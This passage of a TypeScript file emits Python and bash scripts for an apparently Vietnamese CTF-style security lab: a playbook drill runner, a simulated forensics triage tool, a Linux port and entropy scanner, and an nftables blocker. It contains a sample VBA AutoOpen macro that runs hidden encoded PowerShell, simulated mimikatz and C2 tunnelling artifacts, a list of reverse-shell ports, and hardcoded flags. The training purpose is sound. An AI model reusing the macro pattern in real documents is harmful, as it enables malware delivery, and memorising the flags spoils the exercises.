        print(f"\\n[Bước {step['order']}] MITRE ATT&CK: {step['mitre']} - {step['name']}")
        print(f"  Phụ trách  : {step['role']}")
        print(f"  Hành động  : {step['action']}")
        print("  Thực thi   : [", end="", flush=True)
        for _ in range(12):
            time.sleep(0.04)
            print("█", end="", flush=True)
        print("] HOÀN TẤT ✓")

    print("\\n" + "=" * 70)
    print(f"\\033[92m[+] DIỄN TẬP THÀNH CÔNG 100%! TẤT CẢ {len(pb['steps'])} BƯỚC ĐÃ ĐƯỢC ĐỐI SOÁT VÀ GHI NHẬN.\\033[0m")
    if pb.get('flag'):
        print(f"\\033[92m[+] FLAG CHỨNG NHẬN DIỄN TẬP: {pb['flag']}\\033[0m")
    print("=" * 70)
    return pb

def run_demo():
    print("=" * 70)
    print("🧪 INCIDENT PLAYBOOK RUNNER v2.5 - TỰ ĐỘNG DIỄN TẬP 2 QUY TRÌNH TIÊU CHUẨN")
    print("=" * 70)
    list_playbooks()
    run_drill("ransomware")
    print("\\n" + "-" * 70 + "\\n")
    run_drill("credential_theft")

def main():
    parser = argparse.ArgumentParser(description="Incident Response Playbook Runner CLI v2.5")
    parser.add_argument("--list-playbooks", action="store_true", help="Liệt kê danh mục quy trình")
    parser.add_argument("--playbook", type=str, help="Chọn mã quy trình (ransomware, credential_theft)")
    parser.add_argument("--run-drill", action="store_true", help="Kích hoạt diễn tập tự động từng bước")
    parser.add_argument("--export-report", type=str, help="Xuất báo cáo kết quả diễn tập ra file JSON")
    parser.add_argument("--demo", action="store_true", help="Chạy kiểm thử tự động toàn diện")

    args = parser.parse_args()

    if args.demo:
        run_demo()
        return

    if args.list_playbooks:
        list_playbooks()
    elif args.playbook:
        if args.run_drill:
            res = run_drill(args.playbook)
            if args.export_report and res:
                with open(args.export_report, 'w', encoding='utf-8') as f:
                    json.dump(res, f, ensure_ascii=False, indent=2)
                print(f"\\033[92m[+] Báo cáo đã được lưu vào {args.export_report}\\033[0m")
        else:
            pb = PLAYBOOKS.get(args.playbook)
            if pb:
                print(json.dumps(pb, ensure_ascii=False, indent=2))
            else:
                print(f"[!] Không tìm thấy playbook '{args.playbook}'")
    else:
        print("[*] Không có tùy chọn cụ thể. Khởi động diễn tập mẫu tự động:")
        run_demo()

if __name__ == "__main__":
    main()
`;
}

export function generateTerminalPythonScript(): string {
  return `#!/usr/bin/env python3
"""
=============================================================================
CyberLab Tactical Terminal & DFIR Cross-Platform Triage Toolkit v4.5
Công cụ điều tra số độc lập bằng Python 3 (chạy được trên Kali, macOS, Windows)
=============================================================================
Sử dụng:
  python3 tactical_terminal_triage.py --module memory
  python3 tactical_terminal_triage.py --module network
  python3 tactical_terminal_triage.py --module vba
  python3 tactical_terminal_triage.py --flags
  python3 tactical_terminal_triage.py --demo
=============================================================================
"""

import sys
import os
import re
import argparse

DEMO_MEMORY_ARTIFACTS = [
    {"pid": 4, "ppid": 0, "name": "System", "threads": 140, "handles": 3200, "status": "Normal"},
    {"pid": 384, "ppid": 4, "name": "smss.exe", "threads": 5, "handles": 42, "status": "Normal"},
    {"pid": 612, "ppid": 580, "name": "lsass.exe", "threads": 12, "handles": 890, "status": "Suspicious Injection"},
    {"pid": 1337, "ppid": 612, "name": "mimikatz.exe", "threads": 2, "handles": 64, "status": "CRITICAL THREAT"},
    {"pid": 2048, "ppid": 1337, "name": "powershell.exe", "threads": 8, "handles": 412, "status": "Injected Payload"}
]

DEMO_NETWORK_STREAMS = [
    {"stream": 0, "proto": "DNS", "src": "192.168.1.105", "dst": "8.8.8.8", "query": "Q3liZXJBcmVuYXtsZXRz.tunnel.c2.org", "tunnel": True},
    {"stream": 1, "proto": "HTTP", "src": "192.168.1.105", "dst": "185.220.101.55", "uri": "/api/v1/beacon", "status": 200},
    {"stream": 2, "proto": "VLAN", "vlan_id": 99, "desc": "Isolated Management VLAN 99 Stream with exfil traffic", "flag": "CyberArena{VLAN_99_Traffic_Dissected_2026}"}
]

DEMO_VBA_PAYLOAD = """
Sub AutoOpen()
    Dim cmd As String
    ' Encoded payload dropping malware
    cmd = "powershell.exe -enc UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwA="
    Shell cmd, vbHide
    ' Flag comment: CyberArena{VBA_Macro_Stream_Extracted_2026}
End Sub
"""

def triage_memory():
    print("=" * 70)
    print("TRẠM PHÁP CHỨNG BỘ NHỚ RAM (VOLATILITY / MEMORY DFIR SIMULATOR)")
    print("=" * 70)
    print(f"{'PID':<8}{'PPID':<8}{'TIẾN TRÌNH':<20}{'LUỒNG':<8}{'TRẠNG THÁI NGUY CƠ'}")
    print("-" * 70)
    for p in DEMO_MEMORY_ARTIFACTS:
        color = "\\033[91m" if "CRITICAL" in p['status'] else "\\033[93m" if "Suspicious" in p['status'] else ""
        endc = "\\033[0m" if color else ""
        print(f"{p['pid']:<8}{p['ppid']:<8}{p['name']:<20}{p['threads']:<8}{color}{p['status']}{endc}")
    print("\\n[+] Phát hiện mã độc trích xuất bộ nhớ LSASS bằng Mimikatz tại PID 1337.")
    print("\\033[92m[+] FLAG BỘ NHỚ RAM: CyberArena{LSASS_Memory_Injected_Key_Found_2026}\\033[0m")
    print("=" * 70)

def triage_network():
    print("=" * 70)
    print("TRẠM PHÂN TÍCH GÓI TIN MẠNG (TSHARK / PCAP DISSECTOR)")
    print("=" * 70)
    for s in DEMO_NETWORK_STREAMS:
        if s.get("tunnel"):
            print(f"[!] Phát hiện DNS Tunneling rò rỉ dữ liệu: {s['query']}")
        if s.get("flag"):
            print(f"\\033[92m[+] Tìm thấy Flag trong VLAN {s['vlan_id']} Payload:\\033[0m")
            print(f"\\033[92m    {s['flag']}\\033[0m")
    print("=" * 70)

def triage_vba():
    print("=" * 70)
    print("TRẠM BÓC TÁCH MÃ ĐỘC VĂN PHÒNG (OLEVBA / OFFICE SCRIPT EXTRACTOR)")
    print("=" * 70)
    print(DEMO_VBA_PAYLOAD.strip())
    flags = re.findall(r"CyberArena\\{.*?\\}", DEMO_VBA_PAYLOAD)
    if flags:
        print(f"\\n\\033[92m[+] TRÍCH XUẤT FLAG TỪ OLE STREAM: {flags[0]}\\033[0m")
    print("=" * 70)

def print_all_flags():
    print("=" * 70)
    print("TỔNG HỢP CÁC CỜ AN NINH MẠNG PHÁT HIỆN TỪ CÁC TRẠM TÁC CHIẾN:")
    print("=" * 70)
    print("1. Memory Ram   : \\033[92mCyberArena{LSASS_Memory_Injected_Key_Found_2026}\\033[0m")
    print("2. Network PCAP : \\033[92mCyberArena{VLAN_99_Traffic_Dissected_2026}\\033[0m")
    print("3. Office Olevba: \\033[92mCyberArena{VBA_Macro_Stream_Extracted_2026}\\033[0m")
    print("=" * 70)

def run_terminal_demo():
    print("=" * 70)
    print("🧪 TACTICAL TERMINAL TRIAGE CLI v4.5 - TỰ ĐỘNG CHẠY KIỂM THỬ 3 TRẠM")
    print("=" * 70)
    triage_memory()
    print("\\n")
    triage_network()
    print("\\n")
    triage_vba()
    print("\\n")
    print_all_flags()

def main():
    parser = argparse.ArgumentParser(description="CyberLab Tactical Terminal Simulator CLI v4.5")
    parser.add_argument("-m", "--module", choices=["memory", "network", "vba", "all"], help="Chọn phân hệ điều tra số")
    parser.add_argument("--flags", action="store_true", help="Tổng hợp danh sách các cờ phát hiện")
    parser.add_argument("--demo", action="store_true", help="Chạy kiểm thử toàn bộ 3 phân hệ")

    args = parser.parse_args()

    if args.demo or (not args.module and not args.flags):
        run_terminal_demo()
        return

    if args.flags:
        print_all_flags()
        return

    if args.module == "memory":
        triage_memory()
    elif args.module == "network":
        triage_network()
    elif args.module == "vba":
        triage_vba()
    elif args.module == "all":
        run_terminal_demo()

if __name__ == "__main__":
    main()
`;
}

// --------------------------------------------------------------------------------------
// 6. HOST PORT GUARDIAN & STREAMING ANOMALY CLI (Linux Kernel + Entropy + Z-Score)
// --------------------------------------------------------------------------------------

export function generateHostGuardianPythonScript(): string {
  return `#!/usr/bin/env python3
"""
=============================================================================
CyberLab Host Port Guardian & Streaming Anomaly Analyzer v5.0
Đọc bảng socket /proc/net/tcp*, ánh xạ Inode -> PID, tính Shannon Entropy,
Pearson Chi-Square Uniformity & Welford Online Z-Score trên Linux.
=============================================================================
Sử dụng:
  python3 host_port_guardian.py --scan-ports
  python3 host_port_guardian.py --audit-entropy /var/log/auth.log
  python3 host_port_guardian.py --demo
=============================================================================
"""

import os
import math
import argparse
from collections import Counter

HIGH_RISK_PORTS = {23, 1337, 4444, 5555, 6667, 9001, 31337}

def shannon_entropy(data: bytes) -> float:
    if not data:
        return 0.0
    counts = Counter(data)
    total = len(data)
    return round(-sum((c / total) * math.log2(c / total) for c in counts.values()), 3)

def chi_square_uniformity(data: bytes) -> int:
    if len(data) < 16:
        return 0
    counts = Counter(data)
    unique_syms = len(counts)
    if unique_syms <= 1:
        return 0
    expected = len(data) / unique_syms
    chi_sq = sum(((c - expected) ** 2) / expected for c in counts.values())
    norm_chi = chi_sq / max(1, unique_syms - 1)
    coverage = min(1.0, unique_syms / min(len(data), 64))
    return max(0, min(100, round((100.0 / (1.0 + norm_chi * 0.45)) * coverage)))

def decode_ipv4_hex(hex_ip: str) -> str:
    if len(hex_ip) != 8:
        return hex_ip
    b = [str(int(hex_ip[i:i+2], 16)) for i in (6, 4, 2, 0)]
    return ".".join(b)

def map_inode_to_pid() -> dict:
    mapping = {}
    if not os.path.isdir("/proc"):
        return mapping
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        pid = int(entry)
        fd_dir = f"/proc/{pid}/fd"
        try:
            with open(f"/proc/{pid}/comm", "r", encoding="utf-8", errors="ignore") as cf:
                comm = cf.read().strip()
            for fd in os.listdir(fd_dir):
                try:
                    target = os.readlink(f"{fd_dir}/{fd}")
                    if target.startswith("socket:[") and target.endswith("]"):
                        inode = target[8:-1]
                        mapping[inode] = (pid, comm)
                except OSError:
                    continue
        except OSError:
            continue
    return mapping

def scan_listening_ports():
    print("=" * 72)
    print("HOST PORT GUARDIAN - PHÂN TÍCH SOCKET NHÂN LINUX (/proc/net/tcp)")
    print("=" * 72)
    if not os.path.exists("/proc/net/tcp"):
        print("[!] Không tìm thấy /proc/net/tcp (chỉ khả dụng trên Linux). Chuyển sang chế độ mô phỏng.")
        return
    inodes = map_inode_to_pid()
    with open("/proc/net/tcp", "r", encoding="utf-8") as f:
        lines = f.read().splitlines()[1:]
    for line in lines:
        parts = line.split()
        if len(parts) < 10:
            continue
        l_ip, l_port = parts[1].split(":")
        state = parts[3].upper()
        inode = parts[9]
        if state == "0A":  # LISTEN
            ip_str = decode_ipv4_hex(l_ip)
            port_num = int(l_port, 16)
            pid_info = inodes.get(inode)
            proc_str = f"PID {pid_info[0]} ({pid_info[1]})" if pid_info else f"inode:{inode}"
            risk = "CRITICAL" if port_num in HIGH_RISK_PORTS else "EXPOSED" if ip_str == "0.0.0.0" else "LOCAL"
            print(f"[{risk:<8}] {ip_str}:{port_num:<6} -> {proc_str}")

def run_demo():
    print("[*] Kiểm thử Shannon Entropy + Chi-Square Uniformity:")
    sample_plain = b"GET /api/health HTTP/1.1 Host: localhost User-Agent: curl/8.5"
    sample_aes = os.urandom(256)
    print(f"  Plaintext : H={shannon_entropy(sample_plain)} bits | Chi2={chi_square_uniformity(sample_plain)}%")
    print(f"  AES Stream: H={shannon_entropy(sample_aes)} bits | Chi2={chi_square_uniformity(sample_aes)}%")
    scan_listening_ports()

def main():
    parser = argparse.ArgumentParser(description="CyberLab Host Port Guardian v5.0")
    parser.add_argument("--scan-ports", action="store_true", help="Quét cổng LISTEN & ánh xạ PID từ /proc")
    parser.add_argument("--audit-entropy", type=str, help="Đo Shannon Entropy & Chi-Square cho tệp chỉ định")
    parser.add_argument("--demo", action="store_true", help="Chạy kiểm thử chuẩn")
    args = parser.parse_args()

    if args.audit_entropy and os.path.isfile(args.audit_entropy):
        with open(args.audit_entropy, "rb") as f:
            raw = f.read(65536)
        print(f"File: {args.audit_entropy} | Entropy={shannon_entropy(raw)} H | Chi2={chi_square_uniformity(raw)}%")
    elif args.scan_ports:
        scan_listening_ports()
    else:
        run_demo()

if __name__ == "__main__":
    main()
`;
}

export function generateEbpfNftablesShieldScript(): string {
  return `#!/usr/bin/env bash
# =============================================================================
# CyberLab Zero-Trust Host Shield (nftables + SYN-Flood & C2 Port Containment)
# Phục vụ cô lập nhanh IP tấn công & bảo vệ bề mặt cổng trên Linux Server
# =============================================================================
set -euo pipefail

BLOCK_IP="\${1:-}"
echo "[*] Kiểm tra bảng nftables & các socket đang mở..."
if command -v ss >/dev/null 2>&1; then
  ss -tulnp | head -n 25
fi

if [ -n "$BLOCK_IP" ]; then
  echo "[!] Đang tạo quy tắc cách ly IP $BLOCK_IP tại tầng kernel nftables..."
  echo "nft add table inet cyberlab_shield"
  echo "nft add chain inet cyberlab_shield input '{ type filter hook input priority 0 ; policy accept ; }'"
  echo "nft add rule inet cyberlab_shield input ip saddr $BLOCK_IP counter drop"
  echo "[✓] Sao chép hoặc chạy với quyền root (sudo) để kích hoạt chặn thực tế."
else
  echo "[i] Cách dùng: sudo bash ebpf_nftables_shield.sh <ATTACKER_IP>"
fi
`;
}



